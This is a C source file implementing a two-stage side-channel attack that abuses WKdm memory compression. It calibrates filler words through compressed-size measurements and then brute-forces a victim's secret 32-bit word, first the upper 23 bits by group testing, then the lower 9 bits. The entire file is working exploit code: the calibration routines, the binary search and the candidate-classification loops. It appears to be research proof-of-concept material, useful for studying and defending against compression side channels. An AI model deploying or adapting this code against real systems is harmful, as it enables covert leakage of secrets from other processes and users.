#include <assert.h>
#include <limits.h>
#include <string.h>

#include "attack.h"
#include "solver.h"

#define STAGE1_BIT9_PASSES 2
#define STAGE1_PROGRESS_INTERVAL 100

#define STAGE2_EXACT_SUFFIX 0x42u
#define STAGE2_LOWER_CANDIDATE_COUNT 512u
#define STAGE2_PROGRESS_INTERVAL 128

/* Filler calibration — shared by both stages.
 *
 * Measure slot_chunks at T=CAL_DENSE_MIN (chunks_floor), then binary-search in
 * [CAL_DENSE_MIN, CAL_MAX_TARGET] for the smallest T with slot_chunks >
 * chunks_floor (next 64-byte boundary in the dense region). Dense dynamic-
 * programming spacing is 2 bits, within the MISS/PARTIAL and PARTIAL/EXACT
 * margins.
 */
#define CAL_MAX_TARGET    680   /* max filler bits (k=5 groups = 20 words = 80 bytes) */
#define CAL_DENSE_MIN     100   /* target below this is in sparse dynamic-programming region */
#define CAL_N_RETRIES     20    /* max attempts per oracle query */
#define CAL_DELTA_MAX     1024  /* clean-measurement threshold */
#define CAL_MAX_FILLER    32    /* max filler words in any decomposition */
#define CAL_MAX_PROBE     16    /* max probe words (Stage 1 group test) */
#define CAL_SEND_LEN      (CAL_MAX_FILLER + CAL_MAX_PROBE)

/* Probes always carry one low bit so upper23==0 can be tested hitting the ZERO edge case in compression. */
static inline uint32_t make_stage1_probe(uint32_t upper22_shifted, int bit9) {
  return upper22_shifted
       | ((uint32_t)(bit9 != 0) << 9)
       | ATTACK_STAGE1_PROBE_LOW_BITS;
}

static void build_stage1_group_candidates(uint32_t* candidates, uint32_t group, int bit9) {
  for (int slot = 0; slot < ATTACK_MULTI_K; slot++) {
    uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
    candidates[slot] = make_stage1_probe(upper22 << 10, bit9);
  }
}

/*
 * A "clean" delta is a positive compressed-bytes step small enough to be
 * one victim page alone (not batched with a churn worker's page).
 * Calibration doesn't yet know the target signal, so we only bound by
 * magnitude.
 */
static inline int delta_is_clean(int64_t delta) {
  return delta > 0 && delta < CAL_DELTA_MAX;
}

/*
 * Find nearest decomposable target to `mid` within (lo, hi). Searches the
 * sequence mid+0, mid±2, mid±4, ..., mid±18 and returns the first hit.
 * Returns -1 if none found. prefix_decompose guards its own bounds.
 */
static int find_feasible_near(int mid, int lo, int hi) {
  for (int step = 0; step <= 18; step += 2) {
    for (int sign = 1; sign >= -1; sign -= 2) {
      int test = mid + sign * step;
      wkdm_packet_counts_t tc;
      if (test > lo && test < hi && prefix_decompose(test, &tc)) return test;
      if (step == 0) break;  /* ±0 is the same point */
    }
  }
  return -1;
}

/*
 * Measure the slot_chunks count for one clean sample of `send_buf`.
 * Retries until a clean sample arrives. Returns 0 on persistent failure.
 */
static size_t cal_measure_chunks(const attack_ctx_t *ctx, const uint32_t *send_buf) {
  for (int i = 0; i < CAL_N_RETRIES; i++) {
    int64_t d = send_and_measure(ctx, send_buf, CAL_SEND_LEN, ATTACK_MEAS_TIMEOUT_NS);
    if (delta_is_clean(d)) return ((uint64_t)d + 63u) / 64u;
  }
  return 0;
}

/*
 * Build [filler(target) | probe] and measure its compressed size in chunks.
 * Returns 0 if target is infeasible or the measurement failed.
 */
static size_t measure_target_chunks(const attack_ctx_t *ctx, int target,
                                    int bucket, int filler_bit9,
                                    const uint32_t *probe, int probe_len) {
  wkdm_packet_counts_t counts;
  if (!prefix_decompose(target, &counts)) return 0;
  uint32_t send_buf[CAL_SEND_LEN] = {0};
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, send_buf);
  memcpy(send_buf + flen, probe, (size_t)probe_len * sizeof(uint32_t));
  return cal_measure_chunks(ctx, send_buf);
}

/*
 * Binary search for smallest feasible target where [filler(T) | probe]
 * crosses `threshold`.  Returns converged hi, -1 on failure.
 */
static int cal_bsearch(const attack_ctx_t *ctx, int bucket, int filler_bit9,
                      const uint32_t *probe, int probe_len, size_t threshold,
                      int lo_target, int hi_target, int *queries) {
  int lo = lo_target, hi = hi_target;
  while (hi - lo > 2) {
    int mid = ((lo + hi) / 2) & ~1;
    int target = find_feasible_near(mid, lo, hi);
    if (target < 0) { lo = mid; continue; }

    (*queries)++;
    size_t chunks = measure_target_chunks(ctx, target, bucket, filler_bit9, probe, probe_len);
    if (chunks == 0) { lo = mid; continue; }
    if (chunks > threshold) hi = target;
    else lo = target;
  }
  return hi;
}

/*
 * Calibrate a filler for the given probe so that [filler | probe] lands
 * just past a 64-byte pool boundary.  The MATCH outcome (one probe word
 * substitutes a lower-weight encoding, e.g. MISS→PARTIAL for Stage 1 or
 * PARTIAL→EXACT for Stage 2) falls one bucket below the calibrated hi.
 *
 * filler_bit9 should be the opposite of any probe word's bit9, so filler
 * upper-23 bits can't accidentally collide with a probe candidate sharing
 * its bucket.
 */
static int find_filler(const attack_ctx_t *ctx,
                       const uint32_t *probe, int probe_len,
                       int bucket, int filler_bit9,
                       uint32_t *filler_out, calibration_t *cal) {
  memset(cal, 0, sizeof(*cal));
  assert(probe_len <= CAL_MAX_PROBE);

  int queries = 2;

  /* Anchor the bsearch: measure at both endpoints and verify a transition
   * exists between them. Both endpoints are known decomposable by inspection. */
  size_t chunks_floor = measure_target_chunks(ctx, CAL_DENSE_MIN, bucket, filler_bit9, probe, probe_len);
  size_t chunks_max   = measure_target_chunks(ctx, CAL_MAX_TARGET, bucket, filler_bit9, probe, probe_len);
  if (chunks_floor == 0 || chunks_max == 0 || chunks_max <= chunks_floor) {
    LOG_WARN("find_filler: no transition in [%d, %d] (floor=%zu, max=%zu)\n",
             CAL_DENSE_MIN, CAL_MAX_TARGET, chunks_floor, chunks_max);
    return -1;
  }
  LOG_INFO("find_filler: chunks_floor(T=%d)=%zu\n", CAL_DENSE_MIN, chunks_floor);

  int hi = cal_bsearch(ctx, bucket, filler_bit9, probe, probe_len, chunks_floor,
                      CAL_DENSE_MIN, CAL_MAX_TARGET, &queries);
  if (hi < 0) return -1;

  wkdm_packet_counts_t counts;
  if (!prefix_decompose(hi, &counts)) {
    LOG_WARN("find_filler: hi=%d not decomposable\n", hi);
    return -1;
  }
  int flen = build_prefix_filler(&counts, bucket, filler_bit9, filler_out);

  uint32_t send_buf[CAL_SEND_LEN] = {0};
  memcpy(send_buf, filler_out, (size_t)flen * sizeof(uint32_t));
  memcpy(send_buf + flen, probe, (size_t)probe_len * sizeof(uint32_t));
  size_t chunks_hi = cal_measure_chunks(ctx, send_buf);
  queries++;
  if (chunks_hi == 0) { LOG_WARN("find_filler: chunks_hi measurement failed\n"); return -1; }

  cal->counts        = counts;
  cal->nomatch_delta = (int)(chunks_hi * 64);
  cal->match_delta   = (int)((chunks_hi > 0 ? chunks_hi - 1 : 0) * 64);
  LOG_INFO("find_filler: hi=%d M=%d P=%d E=%d Z=%d bucket=%d bit9=%d (%d words, %d queries) match=%d nomatch=%d\n",
           hi, counts.miss, counts.partial, counts.exact, counts.zero,
           bucket, filler_bit9, flen, queries, cal->match_delta, cal->nomatch_delta);
  return 0;
}

/*
 * Stage 1: recover the upper 23 bits (upper22 + bit9) of the victim word.
 *
 * Two passes (bit9=0, bit9=1). Each pass calibrates one 16-MISS group
 * filler; on a group match, a second calibration is done for the 1-MISS
 * narrow-down.  Filler bit9 is the opposite of the pass's bit9, so filler
 * words can never collide with probe candidates in the same bucket.
 */
int run_stage1(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t scan_lo_upper22,
               uint32_t scan_hi_upper22, stage1_result_t* result) {
  memset(result, 0, sizeof(*result));
  result->recovered_bit9 = -1;

  uint64_t stage1_start = now_ns();
  uint64_t cal_ns = 0;
  int groups_tested = 0;

  uint32_t group_lo = scan_lo_upper22 / ATTACK_MULTI_K;
  uint32_t group_hi = scan_hi_upper22 / ATTACK_MULTI_K + 1;
  uint32_t group_count = group_hi - group_lo;
  uint32_t approx_candidates = group_count * ATTACK_MULTI_K * STAGE1_BIT9_PASSES;

  LOG_INFO("Stage 1 group range: %u..%u (%u groups, ~%u candidates)\n", group_lo, group_hi, group_count,
           approx_candidates);

  /* Calibrate the group filler once (bit cost is independent of bit9, so
   * both passes can share). Single-filler cal stays lazy — it depends on
   * fresh state after a group match. */
  calibration_t group_cal;
  {
    uint32_t dummy[CAL_MAX_FILLER];
    uint32_t group_probe[ATTACK_MULTI_K];
    build_stage1_group_candidates(group_probe, 0, /*bit9=*/0);
    uint64_t cal_start = now_ns();
    int rc = find_filler(ctx, group_probe, ATTACK_MULTI_K, /*bucket=*/0, /*filler_bit9=*/0, dummy, &group_cal);
    cal_ns += now_ns() - cal_start;
    if (rc < 0) { LOG_ERROR("group filler calibration failed\n"); return -1; }
  }

  for (int bit9 = 0; bit9 < STAGE1_BIT9_PASSES && !result->found; bit9++) {
    LOG_INFO("bit9=%d pass\n", bit9);

    /* Rebuild group filler words with this pass's bit9 (opposite of probes). */
    uint32_t group_filler[CAL_MAX_FILLER];
    build_prefix_filler(&group_cal.counts, /*bucket=*/0, /*filler_bit9=*/!bit9, group_filler);

    for (uint32_t group_idx = 0; group_idx < group_count && !result->found; group_idx++) {
      uint32_t group = group_lo + group_idx;

      uint32_t candidates[ATTACK_MULTI_K];
      build_stage1_group_candidates(candidates, group, bit9);

      groups_tested++;
      result->stats.candidates_tested += ATTACK_MULTI_K;

      int group_res = classify_prefix(ctx, group_filler, wkdm_total_packets(&group_cal.counts),
                                      candidates, ATTACK_MULTI_K, retries,
                                      group_cal.match_delta, group_cal.nomatch_delta,
                                      decision_margin);

      if (group_res == CLASSIFY_MATCH) {
        LOG_INFO("Group match at group=0x%X bit9=%d; testing candidates...\n", group, bit9);

        /* Calibrate for the single-probe narrow-down (1 MISS, opposite bit9). */
        uint32_t single_probe[1] = { make_stage1_probe(0, !bit9) };
        uint32_t single_filler[CAL_MAX_FILLER];
        calibration_t single_cal;
        uint64_t single_cal_start = now_ns();
        int single_cal_rc = find_filler(ctx, single_probe, 1, /*bucket=*/0, /*filler_bit9=*/!bit9,
                                        single_filler, &single_cal);
        cal_ns += now_ns() - single_cal_start;
        if (single_cal_rc < 0) {
          LOG_ERROR("bit9=%d: single filler calibration failed\n", bit9);
          continue;
        }

        for (int slot = 0; slot < ATTACK_MULTI_K && !result->found; slot++) {
          uint32_t upper22 = (group * ATTACK_MULTI_K) + (uint32_t)slot;
          uint32_t probe = make_stage1_probe(upper22 << 10, bit9);

          result->stats.candidates_tested++;

          int single_res = classify_prefix(ctx, single_filler, wkdm_total_packets(&single_cal.counts),
                                           &probe, 1, retries,
                                           single_cal.match_delta, single_cal.nomatch_delta,
                                           decision_margin);

          if (single_res == CLASSIFY_MATCH) {
            result->found = 1;
            result->recovered_upper = upper22 << 10;
            result->recovered_bit9 = bit9;
            LOG_INFO("Match at upper22=0x%X bit9=%d (slot %d)\n", upper22, bit9, slot);
          }
        }

        if (!result->found) {
          LOG_WARN("group matched, but no individual candidate matched\n");
        }
      }

      if (groups_tested % STAGE1_PROGRESS_INTERVAL == 0) {
        double elapsed = (double)(now_ns() - stage1_start) / 1e9;
        LOG_PROGRESS("Progress: %d candidates (%.1fs, %.1f candidates/sec)\n",
                     result->stats.candidates_tested, elapsed,
                     result->stats.candidates_tested / elapsed);
      }
    }
  }

  uint64_t total_ns = now_ns() - stage1_start;
  result->stats.calibration_s = (double)cal_ns / 1e9;
  result->stats.elapsed_s = (double)(total_ns - cal_ns) / 1e9;
  return result->found ? 0 : -1;
}

/*
 * Stage 2: recover the lower 9 bits of the victim word.
 *
 * Calibrates filler for a PARTIAL probe (the common case across the 512
 * candidates), then sequentially classifies all 512 lower-9-bit values.
 * The MATCH candidate (low-9 equal to the secret) encodes as EXACT, one
 * bucket below the calibrated PARTIAL baseline.
 */
int run_stage2(const attack_ctx_t* ctx, int retries, int decision_margin, uint32_t recovered_upper,
               int recovered_bit9, stage2_result_t* result) {
  memset(result, 0, sizeof(*result));

  uint32_t stage2_upper = recovered_upper | ((uint32_t)recovered_bit9 << 9);
  int stage2_bucket = WK_HASH(stage2_upper);

  uint64_t cal_start = now_ns();
  uint32_t filler_words[CAL_MAX_FILLER];

  uint32_t probe[1] = { stage2_upper | STAGE2_EXACT_SUFFIX };
  int cal_rc = find_filler(ctx, probe, 1, stage2_bucket, /*filler_bit9=*/!recovered_bit9,
                           filler_words, &result->calibration);
  result->stats.calibration_s = (double)(now_ns() - cal_start) / 1e9;
  if (cal_rc < 0) return -1;

  int filler_len = wkdm_total_packets(&result->calibration.counts);

  result->recovered_word = stage2_upper;

  uint64_t stage2_start = now_ns();

  for (uint32_t lower = 0; lower < STAGE2_LOWER_CANDIDATE_COUNT && !result->found; lower++) {
    uint32_t candidate = stage2_upper | lower;
    result->stats.candidates_tested++;

    int class_res = classify_prefix(ctx, filler_words, filler_len, &candidate, 1, retries,
                                    result->calibration.match_delta, result->calibration.nomatch_delta,
                                    decision_margin);

    if (class_res == CLASSIFY_MATCH) {
      result->found = 1;
      result->recovered_word = candidate;
      LOG_INFO("Found lower=0x%03X\n", lower);
    }

    if (result->stats.candidates_tested % STAGE2_PROGRESS_INTERVAL == 0) {
      double elapsed = (double)(now_ns() - stage2_start) / 1e9;
      LOG_PROGRESS("Progress: %d/%u (%.1fs, %.1f/sec)\n", result->stats.candidates_tested,
                   STAGE2_LOWER_CANDIDATE_COUNT, elapsed, result->stats.candidates_tested / elapsed);
    }
  }

  result->stats.elapsed_s = (double)(now_ns() - stage2_start) / 1e9;

  LOG_INFO("Stage 2 complete: %d tested in %.1fs (%.1f/sec)\n", result->stats.candidates_tested,
           result->stats.elapsed_s, result->stats.candidates_tested / result->stats.elapsed_s);

  return result->found ? 0 : -1;
}
